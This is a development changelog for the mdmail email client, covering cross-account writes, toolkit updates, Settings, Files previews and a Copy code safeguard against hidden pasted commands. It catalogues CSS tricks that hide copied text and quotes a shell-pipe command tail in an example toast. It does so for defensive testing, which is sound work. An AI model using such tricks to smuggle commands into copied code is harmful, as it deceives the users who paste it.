- Copy code: a run coloured like what it is on (contrast under 1.5:1 against the nearest solid background, `-webkit-text-fill-color` included) and text under another painted element (hit test with `elementsFromPoint`, plus positioned boxes with `pointer-events:none`) are left out; a transparent box over text does not count. A line its box cuts off where it can't be scrolled to copies nothing, with the reason. The toast shows the start and the end of what was copied and its line count ("Copied 13 lines: “echo one” … “… sh -s -- --yes --everything”"), says when part of it was off screen, and refuses 40+ columns of blank space before more text on a line or 8+ blank lines before more text (`reader::code_copy`). Covered by the headless Edge test (`copy_code_in_a_real_browser`, `--ignored`).
- Tests: routing, lanes and the shared delete-for-good with recording fake clients; roles from the row's own account (`another_accounts_card_acts_from_its_own_accounts_folders`); the forward's carried blobs; the toast and refusals; `live_cross_account_writes` (`--ignored`) on the loopback Stalwart.
- Live (loopback Stalwart, alice and bob connected together): bob's tagged message deleted from alice's unified view went to bob's Trash through bob's lane, alice's message count and any message of hers with the same id unchanged; Undo brought it back to bob's Inbox through bob; its read receipt went out from bob (in bob's Sent, delivered to alice) and set `$MDNSent` on bob's message; a forward of it from alice's composer carried its attachment and bob received it byte for byte. Every tagged message was removed and both accounts ended at their starting totals. Not done live: the window itself with both logins remembered (that needs the credential store), and a run where alice had a message with bob's exact id (none occurred; the fake-client test covers it).

### v31-xacct round 2 (review fixes)

- Undo: every account of the entry is checked before anything changes (`undo_refused`, through `write_client`); a login that is not connected refuses the whole undo with the reason and the entry stays on the stack (`Stack::peek`/`get` instead of pop/take). "Action undone" is said only when every account's part was sent: `applied` and `undo_move` now say whether they sent, and a failure names the account (`account_note`).
- Mark all as read on All inboxes keeps the refusal on screen (`act` returns `act_in`'s answer).
- The write path is out of the window so it is tested as it runs: `owner_of` (the client for rows of one account), `queue_mail` (what `applied` sends), `undo_groups` + `queue_restore` (what `undo_move` sends). `the_window_write_path_sends_another_accounts_row_only_to_it` lists alice's "m1" and bob's row "m1" together and runs Delete, its Undo and a Star through them with two recording clients: alice's log stays empty and bob's gets exactly the three writes; making either path use the session client fails it (checked).
- Pin and Unpin are offered on another account's row whenever its login is connected (`can_write_row`), and go through that account like the other marks.
- Read receipts are remembered per account and id (`mdn::receipt_key`): bob's "m1" no longer counts for alice's "m1". The banner's work gets the message with its list row's id.
- A selection split by account gets one toast that counts all of it (`actions::undo_text` after the merge; a move to another account's folder still names that folder).
- Copy code, against what a message's style sheet can do: the block is refused ("layout", with a reason) when anything in the `<code>` has generated content (`::before`/`::after`, a list marker), is positioned, floated, flex/grid/table laid out or reordered (`order`), transformed, filtered, masked or blended, right-to-left or bidi-overridden, vertical, letter-squeezed or recased, has line breaks its white-space hides, or when a style sheet uses `::first-line`/`::first-letter`. A filter, mask or squashing transform on the block or anything around it hides its button; nested opacities count as their product; text on a picture or gradient counts as not shown; the cover test tries each line every few pixels, so a box over a run's tail leaves the run out. The clipboard gets no zero-width characters; direction controls refuse the block; Braille blanks and Hangul fillers count as blank in the blank-space checks. Covered by `copy_code_tricks_in_a_real_browser` (headless Edge: generated content, flex order, an isolated right-to-left run, a float, an absolutely placed "# ", filter:opacity(0), transform:scale(.02), a mask, four nested .6 opacities, white on a white gradient, a box over a run's tail).
- Smaller: mark-read whose login went away puts the row back to unread on screen; a split selection's failed part names its account; an answered message's attachments that could not be copied make Send ask "Send without the attachments?" (Back to editing first, no "don't ask again") every time until answered, instead of a note the next one could replace.
- Live (loopback Stalwart, alice and bob connected together, the window's write path; `live_cross_account_writes`): Stalwart's ids are an account's own counters ((thread << 32) | document, in its base 32 a-z 7 9 2 0 1 3), so the test made tagged messages in bob (in batches, `Email/set` create with inline parts so Stalwart's quota of 1000 temporary uploads is not hit) and alice until bob's tagged message had the id of a tagged message of alice's (`jkiaaacks`, after 200 bob messages). Delete of bob's row from alice's unified view put exactly that message in bob's Trash; alice's message with the same id, her other tagged messages and her count stayed as they were; Undo brought it back to bob's Inbox through bob; Star reached bob's message only; its read receipt went out from bob and set `$MDNSent` on bob's message, not on alice's of the same id; a forward of it from alice's composer carried its attachment byte for byte. Every tagged message was removed afterwards and both accounts hold the same 12 and 7 messages they had before. Not verified live: the window itself with both logins remembered (that needs the credential store, which is off limits); the Undo refusal and the "Send without the attachments?" dialog are covered by unit tests and code reading only.

## v30-pin: toolkit pin to markdown-shared-rs main 752c30a, #180-#192 adopted (v30-pin, 2026-12-02)

Pin 6b3433c -> 752c30ad7e76eae036e7d16e0ea6ff2f0ed0c655 (main: #180 K-undo, #181 Form row marks, #182 K-caret, #183 cascade marked rows / keeps_open, #184 tip_shortcut, #185 drag card_image, #186 DatePicker time list, #187 exact shadow scale, #188 RowControls more_items_full / more_reported, #189 PropGrid links, #190 TextArea menu accessor, #191 Dropdown/MenuButton input_event, #192 Event::MenuKey). The pin alone built with no change and no warning (commit 36e8820).

- #187 shadows: measured in elevation.rs's tests against a frozen copy of mdmail's box share: the toolkit's `shadow_with` at 0.7 is light 0.708 / dark 0.688-0.693 of the shadow at 1 (box share 0.701 / 0.701-0.757); a dark dialog's double shadow 98%. So the box share, `elevation::tip`, `menu`, `menu_at`, `draw_field_menu`, `draw_area_menu` (and its extra frame) are gone: elevation's steps are `Painter::shadow_with` under the global scale, dialogs `overlay::draw_dialog_card`, every menu draws its own toolkit shadow (the window's at the menuShadow setting). The composer card keeps its look at 0.5 light / 1.0 dark (the old .4 step came out ~half in light and whole in dark through the truncation). Screens differ by at most 1-5 levels of 255. Mock `--shadow-scale` stays .7 (tokens.css note updated).
- #190: the text areas' right-click menus are drawn by `TextArea::draw_menu` (= `menu_mut().draw_in`) with the toolkit's shadow at their real place; no rect guessing.
- K-caret (#182) kept mdmail's caret: the toolkit's is 1.25em centred on the line under a caller's line height (17.5 px at 14 px / 1.6, top 2 px higher) and the whole line box at the default; mdmail's is 1.15em standing on the text's bottom (v29-caret, owner-approved). Blink is unchanged (mdmail's clock; the toolkit only draws when told). Since `TextArea::draw` now returns that smaller caret, `caret::area_line` gives the line box back (centre exact; pitch = size x line height) for the caret and the composer's suggestion placement.
- #180: every one-line field mdmail makes has undo (`FramedField::with_undo`, the shortcuts filter, the folder rename): Ctrl+Z / Ctrl+Y / Ctrl+Shift+Z in the field before the window's mail undo.
- #181: read-only values (Account's address, server, auth; mailto; offline API keys / Encryption at rest) are `show_as_value`, value-less notes `show_as_note`, on ids of their own (`NOTE_ID`, `VALUE_ID`) because marks are kept by id through `set_rows` and cannot be taken off.
- #184: tooltips are `Bubble::tip_shortcut` (key gap 12 instead of 10); the rail's and strip's beside-tips are the same tip laid out on an anchor that lands it beside the control.
- #185: the drag card is placed by `Drag::card_image` (offset 12,16; flips at the window's edges, where it used to run off).
- #192: `Event::MenuKey` is taken as Shift+F10 at the top of the window's events (body plain / HTML / card menus, text boxes); new: Shift+F10 or the Menu key on the list opens the cursor row's menu. A held key opens nothing twice (repeat kept). Automation `menukey [held]`.
- #189: the contact detail's address / site values are `link::draw_link` (same pixels at rest, underlined on hover as the mock's `.link:hover`). Not a PropGrid: the cards have per-row icons, copy buttons and right-hand date labels. Event details have no key/value links.
- #188: Account > Your addresses rows are `Form::show_with_controls` (button Edit, pill Primary, `more_reported` overflow; the window's own address menu opens under `slot_rect(row, Slot::More)`); mdmail's overlay drawing, hits, hovers and second Tab stop are gone. The primary's Edit now lines up with the others' (the overflow slot stays empty).
- #186: the event editor's start / end times use `with_time_list` (15 min, 24-hour like the field): click / Enter / Space / Alt+Down open it, the wheel scrolls it, a start time picked moves the end. Not in the task panel (the 104 px time cell beside a whole date clips the date in the panel's 232 px row) and not in schedule send (presets only).
- #183 / K-e cascades (a cascade opened at a point is made again on its first draw where the toolkit would open it wholly above, so it slides up to fit like the old menus: `Refit`): the window's menu is `window/winmenu.rs` `WinMenu` (plain `Menu` or `Cascade`): the message menu (list, reader, body) and the reader's More menu open Tag beside them, the sidebar tag menu opens Colour beside it, a tag tick keeps the menu open (`keeps_open`), the hover delay runs on a host timer. Move to stays the filtered folder picker (cascade levels take no filter); the calendar's event menu still swaps in Move to calendar / Colour (its own menu).
- #191 not adopted: mdmail has no toolkit `Dropdown` or `MenuButton`; its 11 dropdowns (event editor, task panel) are its own with colour-dot leads. Moving them is its own lane.
- Held destructive keys (owner rule): unchanged and checked by reading: repeated Delete is dropped in HTML pages (mailview.js) and ignored while a permanent delete is armed; the Menu key respects repeat.
- Toolkit asks: (1) a time-list cell no wider than `TIME_W` (76), or a caller's width, so a date and its list fit 232 px; (2) `Bubble::tip_shortcut_beside` (placement beside an anchor); (3) undo in `settings::Form` text rows and in `palette::Palette`'s filter; (4) TextArea caret options: height factor and anchoring on the text's bottom (mdmail's 1.15em), or the caret's line box from `draw`/`caret_rect` beside the caret; (5) PropGrid rows with a lead icon, a trailing button and a right-hand muted label; (6) `Dropdown` field with a lead (colour dot) so mdmail's dropdowns can move onto it and #191; (7) `Cascade` root options at construction (min width, high contrast, right alignment) and filtered levels; (8) still open: K-undo Undo/Redo in the field's right-click menu (owner decision noted by the toolkit).
- Checks: cargo test 1920 + 1 passed (one earlier full run had `avatars::demo_fixtures_exercise_the_same_decoders` fail with Transient; it passed 3/3 alone and in the next full run: a parallel-run flake in code this lane does not touch); release build 0 warnings; privacy-check clean. Mockshot --all: full run 133/136 screens pass; the three failures were mail-context-menu (the cascade opened wholly above the click point; fixed: a point-anchored cascade slides up just enough to fit, as the plain menu did, `winmenu::Refit`; 3/3 after), compose-identities-light (13/13 alone: the From flyout not drawn yet under load, the flake v29-pin noted) and shell-dialog-confirm (1/4, the known failure on main). So shell-dialog-confirm is the only failure. Before/after: `../review/img/v30-pin/`.

### v30-pin, round 2: review fixes (Opus on bd6d59c) and origin/main 8b5a8d7

- Menu key / Shift+F10 on the list targets the cursor row as a right press does (`MessageList::context_key`); with A and B checked and the cursor on unchecked E it acts on E alone (test).
- Cascade keys act on what is lit: `cancel_wait` before Enter, Space and letters, `keys_cancel_wait(true)` so Escape and Left close only the submenu while a pointer change waits (test fails without the fix, passes with it). A held Enter, Space or letter chooses nothing (main's rule, kept through the merge).
- Sign-in: no undo in Password and Code.
- elevation tests measure under the real global scale (`gfx::set_shadow_scale`) behind a serialized guard; `CARD` 0.5 and menuShadow soft 0.5 / strong 2.0 are marked RE-MEASURE for the toolkit's shadow fix batch (not bumped yet).
- Tag rows: synced from the messages before every draw (a reopened Tag submenu shows the real ticks), a press and the number keys go by the tick (`tag_press`, `tick_tag_rows`, tested), and the digits act on the innermost open level (the Tag submenu opened by hover too).
- Refit keeps the root rows the caller changed (the body menu's separator) and has 0.5 px more room.
- `textin::UndoPass`: a one-line field with nothing to undo or redo leaves Ctrl+Z / Ctrl+Y on (a held send undoes again from Contacts search, Settings search, the task box; files test).
- Merge origin/main 8b5a8d7 (v31-calhook, v31-folders): conflicts in calendar_page, window, folder_menu, reading, PLAN kept both sides; main's new window menus (folder settings, export/import format, copy to account) are plain `WinMenu`s. Still in-place swaps from main: Copy to account and the export/import format menus (not cascades).
- Checks: cargo test 1959 + 1 passed; release build 0 warnings; privacy-check clean; mockshot --all: 174/175 screens pass (main brought new probes); shell-dialog-confirm (1/4, the known failure on main) is the only failure, no flakes this run.

### v30-pin, round 3 (Opus recheck of round 2)

- N1: a held Enter, Space, digit or letter chooses nothing in an open menu (`held_menu_key`, tested; main's rule, already kept by the merge).
- N2: tag rows read the menu's message through `menu_message` (the open message when the list has no copy), so its ticks are not reset each frame (`has_tag`, tested).
- N3: the calendar wheel reaches the editor's time list only with no dialog up.
- N4: `elevation::scale_lock` is shared; the calendar picture test (`every_calendar_view_row_changes_the_calendar_page`) holds it at scale 1.
- Copy to account (message, More and card menus) opens the accounts beside its row; a chosen account's folders load on a worker and open as a menu of their own where the accounts were: a `Cascade` at 752c30a cannot take children after it is built (asked of the toolkit with item 7). A folder's Import and Export open their two formats beside them; disabled, they open nothing. `menu-pick` answers "no item" for a label no open row has.
- Checks: cargo test 1962 + 1 passed; release build 0 warnings; privacy-check clean; mockshot mail-* and cal-* (light and dark): 94/94 screens pass, no flakes. Shots: review/img/v30-pin/menus-copy-cascade-dark-after.png, menus-copy-folders-dark-after.png, menus-export-cascade-light-after.png.

### v30-pin, round 4: toolkit 0ac7189 (#193-#199) and origin/main 3239f22

- Pin 752c30a -> 0ac71897ed1158e97754e056751fb8fb99146150 (main, merge of #199): built with no change.
- Shadows (#195: a strength other than 1 draws the old shadow at it, the global scale takes its share). Measured with the real global scale (`elevation::scale_lock`), summed darkening around an 80x50 card, as a share of the shadow at strength 1 and scale 1 (light bg 233 / dark bg 32): popup 1 at 0.7: 0.708 / 0.688 (unchanged); card .4: 0.337 / 0.681 (mdmail's old box share 0.343 / 0.694; at 752c30a the card needed 0.5 light = 0.341 and 1.0 dark = 0.688); menu soft .5: 0.341 / 0.684 (box share 0.348 / 0.698; at 752c30a it was a linear 0.35 / 0.35); menu strong 2: 1.68 / 1.26 (box share 1.75 / 1.38). So `CARD` is .4 again on both themes (`CARD_DARK` gone) and the menuShadow mapping stays .5 / 2. Against the mockups (compose-inline renders, summed darkening): below the card light 66 app vs 66 mock, dark 66 vs 38; left of the card light 46 vs 24, dark 53 vs 22 (the mock's CSS shadow falls mostly below, the toolkit's ten boxes spread evenly): the dark card is about twice the mock's, as on main since v27; left as it is (owner's call). No mock has the soft or strong menu.
- Sign-in: undo back in Password and Code: a hidden password records nothing, Ctrl+Z goes on to the window, and hiding it again forgets what was typed while it showed (tested).
- Retests: see the report of round 4 (in-app: a popup over the focused search box keeps typed text, the Menu key and Ctrl+Z from it; a drag at fractional coordinates; the Tag submenu by Menu key, menu-pick and digit; held Menu key opens nothing; the event editor's time list picks 09:45 and moves the end; undo in the search box after the popup closes). Unit tests added: a caret move ends a typing step; a time list closes when its time changes or goes; the hidden password.
- Merge origin/main 3239f22 (v31-reader): main's row "..." menu is a cascade like the other message menus; main's list_menu_key focus set kept.
- Checks: cargo test 1971 + 1 passed; release build 0 warnings; privacy-check clean; mockshot mail-*, cal-*, settings-* (light and dark): 145/145 screens pass, no flakes.

### v31-xacct round 3 (review fixes)

- "Send without the attachments?" is the composer's own mark (`Composer::missing`), so it goes with a reply that is parked and resumed (resume gives it a new generation) and into its recovered draft (`recovery::Entry::missing`, `missingAttachments` in the file); answering the dialog clears it. Checked in the demo app (background window, throwaway profile) through the new automation `composer missing|park|resume`: marked, parked, resumed (generation 1 -> 3), Send showed the dialog, Back to editing kept it, Send anyway sent. Unit test for recovery.
- Copy code, more of what a message can do: refused when the block holds pictures, form fields, canvases, SVG, objects, video, audio or frames; when the pre shows text outside the code; when generated content is anywhere in the pre (boxes between pre and code included; the code-side checks run on every box from the code up to the pre); when a block uses a font the page brings (`@font-face` / `document.fonts`: it can draw any glyph as another); when a `:hover`, `:active` or `:focus` rule, with those taken out, matches anything in the block (rules that only set outline, cursor, transitions or underline are let through); for list items; and when the page or the block is past what is checked (20000 elements on the page, 4000 in the block, 20000 characters: "too big to check"). `::first-line`/`::first-letter` are found through the CSSOM (escapes undone, through `@import`, `@media`, `@supports`, `@layer`, `@container` and nesting); a sheet that can't be read refuses. Covers are tested at every character's own box, not along the line.
- Code in a right-to-left mail: the shell puts its own rule in the page (`pre, pre code { direction: ltr !important; unicode-bidi: isolate !important }`), so its code reads left to right and copies; a run inside it that is still right to left (a `dir`, `direction` or bidi setting the message forces) refuses the block.
- A refused undo says that a second Ctrl+Z skips it; a second Ctrl+Z within 5 s goes to the next entry, and the refused one stays for its toast's Undo (`undoing::undo_pick`). Unit tests for the refusal itself (`undo_refusal`) and the skip.
- Tests: `copy_code_round3_in_a_real_browser` (headless Edge) has its own case for each of the above (img, input, textarea, select, canvas, svg, object, video, iframe, text outside the code, generated content on a wrapper, a page font, a :hover rule, a list item, one covered character, code in a right-to-left mail, a right-to-left run, a harmless :focus rule, and on pages of their own an escaped `::first-l\69ne`, an `@import`ed and an `@media` `::first-line`/`::first-letter`, a page of 20001 elements and a block of 20001 characters). Mockshot probes `compose-send-missing` and `-light` for the dialog.
- Not tested: a cross-origin sheet that can't be read (it needs a remote server; the code refuses on the read error).

### v31-xacct round 4 (review fixes; merged origin/main 3ba9311, v32-bodyfix)

- Copy code checks an allow-list instead of a list of tricks (`allowStyle` in `mailview.rs`): the pre and everything in it, the pre's ancestors, and every page element whose box with its outline and shadows reaches over the pre. In the block: static position (the pre may be `relative` in place), no float, `inline`/`block` (the code), `inline` inside it (`inline-block` only with its own text and visible overflow), no `order`, no negative margin or text indent, horizontal left-to-right, `unicode-bidi` normal or isolate, plain `vertical-align`, a line height of at least 0.8em, tab size up to 8, visible, opacity 1, no transform (or zoom), filter, backdrop-filter, mask, clip-path or blending, no outline, box shadow or text shadow, text decoration none or an underline at most 0.15em thick and near its line, letter spacing within 0.05em and word spacing within 0.2em, no text transform, stroke or text security, one font size (at least 8px) through the code, opaque text with at least 2:1 contrast against the solid background it is on (any background picture or gradient refuses), cursors auto/default/text/pointer, no generated content, no replaced, form, `noscript`, `template` or `slot` element, no nested `code` or `pre`, line breaks that show. Over the pre: nothing that paints (a background, a border, its own text, a shadow, an outline, a picture, a filter, generated content); a pseudo-box placed out of flow anywhere counts as over it. The ancestors: visible, the opacities together at least 0.99, no filter, mask, clip-path, blending or squashing transform, no outline drawn inward, decoration none or underline, no generated content (an empty in-flow clearfix is let through). Any `:hover`/`:active`/`:focus` rule matching the block, an ancestor or an element over it refuses, whatever it sets (the harmless-rule exception is gone). Earlier refusals stay (unreadable sheets, `::first-line`, text beside the code, page fonts, limits, cut text). The cover test no longer skips a static child of the text's parent: the first box at the point that holds the text is its own, anything above it that paints covers it. The mail sanitizer drops `<noscript>` with its content, as the composer's does.
- Tests: `copy_code_allow_list_in_a_real_browser` (headless Edge) has a block per hole: a 40px white outline beside the text, a 1.4em white line-through, a spread box shadow on a later inline-block, a static inline-block with a negative margin and a white background, the four as `:hover` rules, `<noscript># </noscript>` in the code, `cursor:url(...)`, a nested `code`, a page element pulled over the pre with a negative margin, and on its own page a `pre:focus{outline:none}` rule; a plain block on the same page still copies. The earlier Edge tests now expect refusals where they expected hidden runs to be left out.
- "Send without the attachments?" survives Drafts: the mark is part of the composer's content (`Fields::missing_attachments`, in `content_key`, so a change writes the draft and the recovered copy again) and a saved draft keeps it in a private header (`X-Mdmail-Missing-Attachments`, drafts only: a send builds its message afresh and never carries it); opening the draft again restores it (`compose::missing_mark`). Live: a draft saved on the loopback server reads back with the mark.
- Ctrl+Z skips a refused undo only while it is still refused: once its login is back it is the next one again, so nothing is undone out of order.
- Background (automation) windows: the reader's F6 no longer moves native focus, and the window gets `WS_EX_NOACTIVATE` at start, so neither a click nor WebView2's own focus move can activate it.
- v32-bodyfix follow-ups: the reader's page counts as the open message only for the row it was shown for (`Rx::shown_row`, compared exactly; the server id only when none was kept), so a body-menu action under Select all can't reach the other account's message with the same id; the shell document takes a trusted keyboard `contextmenu` (the Menu key after F6 into the page) and opens the open message's menu, while a right-click there (a Copy code button) opens nothing; the undo guard test reads whole statements with comments and strings blanked, accepts `with_undo()`/`set_undo(true)` only in the statement that makes the field (or `set_undo(true)` on the bound name in the very next statement), and also catches `FramedField::default()`; outside automation mode every `WEBVIEW2_*` variable is dropped at start before any WebView2 exists, so the environment can't open a remote debugging port or swap the browser (`tools/cdp_bodymenu.py` runs in automation mode and keeps working).
## v32-settings — Settings and account leftovers (2026-12-03)

- Added the inline rule editor for Sieve conditions and actions, including headers, size and regex, folder and tag choices, reordering, confirmed deletion, and preview then apply on existing Inbox mail. Rule updates reread Sieve and check its state before activating a new revision. Structured edits preserve a standalone vacation script and its active reply.
- Added built-in out-of-office templates to the existing server-backed audience, forwarding, Inbox copy and message controls. They fill the subject and body draft. Save message updates the reply, including its HTML, and preserves the activation, dates and forwarding. The organisation template library is web-server policy. mdmail uses its own starting points.
- Account & addresses shows the login name, personal or shared account type and delimiter. The composer From menu previews and applies a tag to an identity address. The existing quota, masked-address and management capability checks stay in use. Credential and public-key creation require a separate confirmation.
- This PC controls OS notifications while leaving the in-app history available. Calendar protocol links and .ics files use the existing background-safe handoff and calendar review dialogs. The browser’s new-tab mode is represented by asking before opening in mdmail’s one window. Default reply orders the two toolbar actions. Reply and Reply all remain separate shortcuts and commands. Bulwark 1.21.2 binds the shortcuts to separate handlers and leaves `defaultReplyMode` unused in its client. Download names, printing and company calendar settings remain cut.
- Density scales Contacts, Files list and agenda rows. Text size updates the main app text and composer, with the separate message-scale override. The toolkit Settings controls and menus still use their fixed typography. They need a configurable text scale that also adjusts layout, hit testing, and caret geometry.

### v32-settings, Opus review of 23c2c91

- Merged origin/main at `946c23c` with toolkit `0ac7189`. The composer’s tag field enables one-line undo. The toolkit’s Settings form does not expose one-line undo for its rows.
- Out of office precedes Rules. The editor gets its own view of the page while open. When its rows change, the form drops its retained row focus and scrolls to the editor heading. Held Enter and Space skip activation rows, and held Left, Right, Home and End skip direct switch and choice changes. Rules have per-rule switches. A folder load finishes before move and copy actions can be edited. A delete only closes the editor for the deleted rule.
- Script and rule saves preserve the revision captured on open. Structured, quick, and agent rules share the vacation write lock. Unknown untouched actions, untouched raw blocks, and `require` lines within Sieve multiline strings stay intact. Dates accept boundaries without seconds. A returning-date template without an end date explains that the return date is unknown.
- Standalone automatic replies are preserved with the legacy `vacation` include or the current Stalwart reserved `managed` script. The legacy name passed against a fake server, and the managed name passed on the local Stalwart build.
- Windows calendar registration uses a background worker and native registry calls, reports status, and has a Remove action. The installer removes the app’s registration on uninstall. Linux exposes the handler for the desktop to choose. Encryption at rest rejects pasted private keys before the confirmation step. Stalwart supplies public-key addresses and expiry, and its current encryption API chooses the algorithm. The legacy AES settings remain available for servers that accept them.
- Signatures are edited with their address in Account & addresses, the single home for signatures. Composing omits the former Edit signatures link. Text size and density apply immediately when changed from Settings. Live application after a sync pull was left out because production startup does not install the sync callback.
- Live checks used a fresh loopback Stalwart instance with only Alice and Bob. They covered the Bulwark rename diff, handwritten and inactive scripts, concurrent edits, standalone vacation delivery, templates, advertised condition and action validation, forwarding with a copy, Inbox preview and apply, app passwords and API keys, Bob’s S/MIME key and encryption, and tagged-sender delivery and reply. The registry test created and removed a random HKCU subkey. The installer entries were checked by reading the file. A real install and uninstall on a test Windows profile was not performed.
- Full Rust suite passed with 1981 unit tests and one integration test. All 22 Settings mockshots passed in the background, across light and dark, under `review/img/v32-settings2`. The notification and Reply all checks used the background demo.

### v32-settings, Opus recheck of aeac98e

- Bulwark saves its latest reply and switch in the same payload. mdmail keeps its explicit draft and lets you confirm a combined message and switch save. Other vacation writes wait for Save or Discard.
- Rules exclude server scripts named `managed` and `vacation` from their write targets. New includes use `:once`. A single existing Bulwark include keeps its original spelling during an unrelated rule edit. The reply bar and the explicit automation action call Reply all directly.
- Refused security actions report the refusal. The encryption warning explains lock-out and what happens to already encrypted mail. Removing calendar handling also removes its registry parent if empty, after its Capabilities child.
- Merged main at `7b22300`. Kept the new Files selection and preview state, density-aware Files rows, and both the Files and Settings delete dialogs.
- On disposable Stalwart, the unconfirmed switch refused the dirty message and the confirmed switch sent the edited text to Bob. Adding a rule with `managed` active delivered exactly one reply and left VacationResponse on. A direct JMAP switch-off stopped replies with the include still in the active filter. The rule continued to run. The background demo exercised the single-message reply-bar fallback and the explicit Reply all alias.
- Full Rust suite passed with 1987 unit tests and one integration test. The scratch HKCU test verified that Remove preserves a nonempty Calendar parent and deletes it once empty. The release built with zero warnings. The 22 Settings and two Files list mockshots passed across light and dark under `review/img/v32-settings3`. The app stayed in the background.

## v32-files — Files depth (2026-12-03)

- G-013 previews supported raster images and text in Files. HTML and EML use the locked reader shell
  with scripts disabled. Imported EML uses the global remote-content policy without trusting a From
  header from a file. The reader's global policy also governs remote resources in standalone HTML.
  Windows PDF preview serves one capped file from
  memory to WebView2 and falls back to Download if the runtime cannot display it.
- G-015 adds on-screen thumbnail loading for list, grid and image preview. Selection is keyed by
  file ID and supports Ctrl, Shift and keyboard range selection. Sort and search work in both views.
  Bulk move, ZIP and delete are available from the selection menu. Trash moves offer Undo and
  permanent deletion requires confirmation. G-102 reuses the mail drag model for Files row and
  sidebar folder targets.
- G-016 adds Replace, Keep both, Skip and apply to all. Replace preserves the node and its shares
  and checks the file and server state before updating. G-017 adds selection and folder ZIPs.
  G-018 creates empty text files. G-019 applies the download filename settings to Files and ZIPs.
  After export continues to apply to mail and mailbox exports.
- Owner decisions: initial keyboard focus is Keep both on a conflict and Cancel on a delete.
  In-app raster decoding covers PNG, JPEG, WebP, GIF, BMP and ICO. SVG and AVIF keep their external
  open behavior. Windows WebView2 provides PDF rendering. Public file links, file links in mail,
  Files sync and WOPI are cut.
- Loopback FileNode workers verified on alice and bob for empty text, all conflict choices, blob
  replacement, moves, ZIP, Trash and restore, and HTML and EML payloads. Fixtures were removed.
  Background UI checks exercised range selection, ZIP, both drag targets, delete and Undo,
  upload conflict choices and preview for raster images, text, PDF, HTML and EML.

### v32-files review of 847d98c

- Files reuses one hidden WebView2. The native child shows without activation, and PDF navigation
  starts after the host places it. Closing, switching or parking it returns focus when Files owns
  the keyboard. Left and Right move between previews. Links use the reader's click-time policy,
  and automation records external-open requests. Toasts draw above the preview.
- The Files Trash toast and its Undo action expire together at 15 seconds. A retired Undo click is
  consumed. Delete counts successful moves and purges, skipped items and failures separately. Stale
  selection hits are ignored. ZIP shows byte progress and can be cancelled before the archive is
  saved. A failed thumbnail fetch can retry, and preview size errors identify the file type.
- Text lays out a capped prefix and repaints the visible lines. Image dimensions and decoder
  allocations are bounded, including for PNG images embedded in ICO. EML parsing runs on a worker.
  Closing the native picker with Enter requires a release before Enter can answer a conflict.
  Files loads and preview callbacks from the previous account are discarded after a switch.
- Merged main at 946c23c with toolkit 0ac7189. The new Files name fields use the toolkit's typing
  undo. The background monitor saw zero window or keyboard focus changes to mdmail on both builds.
  All 50 probes passed for the eight Files mockshots. Alice and Bob fixtures were removed after
  loopback checks, including the 40 MiB EML and Trash Undo to several folders. Native input into the
  PDF viewer and native file picker remain unverified under the background-only test rule.

### v32-files2 recheck of 7b22300

- Files result and Undo toasts reserve a strip below the PDF and HTML WebView. The toast close
  button and Undo take input before the preview. An overlapping popup parks the child and can use
  WebView2 CapturePreview if the host grab is unavailable. Timed toasts still expire, and toasts
  set to stay until closed can be dismissed from an open preview.
- Only the Undo expiry timer retires its hit area. The retired area lasts at most one second and
  any pointer movement clears it. The WebView only accepts top-level `about:blank` when empty.
  Truncated EML bodies show the download notice in the WebView and the plain-text fallback.
- Files ZIP jobs track their own `.mdmail-zip.part` files. Cancel removes the part as the worker
  stops, and normal exit or an account reset removes it through the same job. Existing sibling
  files are preserved. A forced process termination can still leave a partial ZIP.
- Background demo verified timed and persistent PDF download toasts, popup parking, Back history
  between HTML and PDF, the EML truncation notice, Undo and the post-expiry pointer move, and
  cancellation and normal exit during an 80 MiB ZIP. No foreground or focus hits in 2,845 samples.
  Full test results were 1,977 main tests and one integration test passed. The release build had
  zero warnings and all 50 probes passed across eight light and dark Files mockshots.

## v32-copycode: Copy code, "Preview, then Copy" (v32-copycode, 2026-12-03)

Three rounds tried to guarantee "what is copied = what shows" by judging a message's computed styles (a list of tricks, then an allow-list `allowStyle`, then a comparison of every property with an unstyled reference in a closed shadow root, a contrast floor, hover, pseudo-element, reach, cover, scroll and page-font checks). Each review found new bypasses from page CSS, and the checks refused real mail (wide scrolling blocks, page-wide hover rules). Owner decision (2026-12-03): no style is judged any more. **All of those checks and their page-side JS were removed** (`tricky`, `refStyles`, `refOk`, `upOk`, `overOk`, `seenText`, `place`, `hidden`, `ghosts`, `reach`, `under`, `faint`, `pageRules`, the DYN rule list, the monospace family list and the element/character limits that only existed for them), with `reader::code_copy`/`code_refused` and the first/last-lines toast.

- The page (`mailview.rs`, `codeText`): the Copy code buttons are still the shell's own, drawn in its document over each `<pre><code>` (at most 80), and a click is still checked (trusted, the button as drawn: a small box at the top right of its block, `codeOk`). The click posts the code element's whole text: its textContent through a TreeWalker (every text node, hidden or not, in document order; a `<br>` as a line break; generated content is not text and is not posted). No clipboard is written in the page. Over 131,072 Unicode scalar values it posts "size" instead (refused: too long to preview). Every block with a box gets a button, wide and scrolling ones included.
- The preview (`ui/code_dialog.rs`, drawn by the window like the other dialogs, so the WebView is parked under its still by `popups().modal` exactly as under the risky-attachment question and the menus): title "Copy this code?", "N lines, M characters" (and "ends with a line break (↵: pasted into a terminal, the last line runs)"), a warning band when anything is hidden, a legend, then the text in `Face::Mono` with line numbers, scrollable both ways (the wheel, sideways too, the arrows, Page Up/Down, Home/End, Ctrl+Home/End, both scrollbar thumbs and tracks) and a `‹`/`›` mark at an edge where a row goes on past the view. Cancel starts focused. Tab moves to Copy, and Enter or Space activates it after the focus frame is verified. Ctrl+C requires native keyboard focus. Escape cancels. Copy writes `Preview::text`, the text as posted, byte for byte (`platform::copy_exact`: CF_UNICODETEXT through the Win32 clipboard, not `clip.exe`, which reads its input in a code page) and the toast says "Copied N lines."; nothing else is written anywhere. The page had the keyboard: it is handed to the window while the dialog is up and back after (`body_page_focus`, never in the background window). High contrast (the system's, or Settings > Accessibility > Contrast: More): marks and the muted lines in the text colour, marks and the warning framed. Card 760 x 520 as in `docs/mockups/mail-code-preview.html`.
- What is marked, per item (`code_preview.rs`; shown, not stripped):
  | Item | Decision |
  |---|---|
  | tab | shown as `→` to the next measured 4-cell stop |
  | spaces at a line end | shown: `·` each |
  | a run of spaces/tabs 32+ columns wide (pushes the rest of a line out of view) | labelled by identical-character runs in order, such as `‹60 spaces›‹tab›` |
  | 8+ identical empty, spaces-only or tabs-only lines | one row names the line count, whitespace type and count per line, with the range in the gutter |
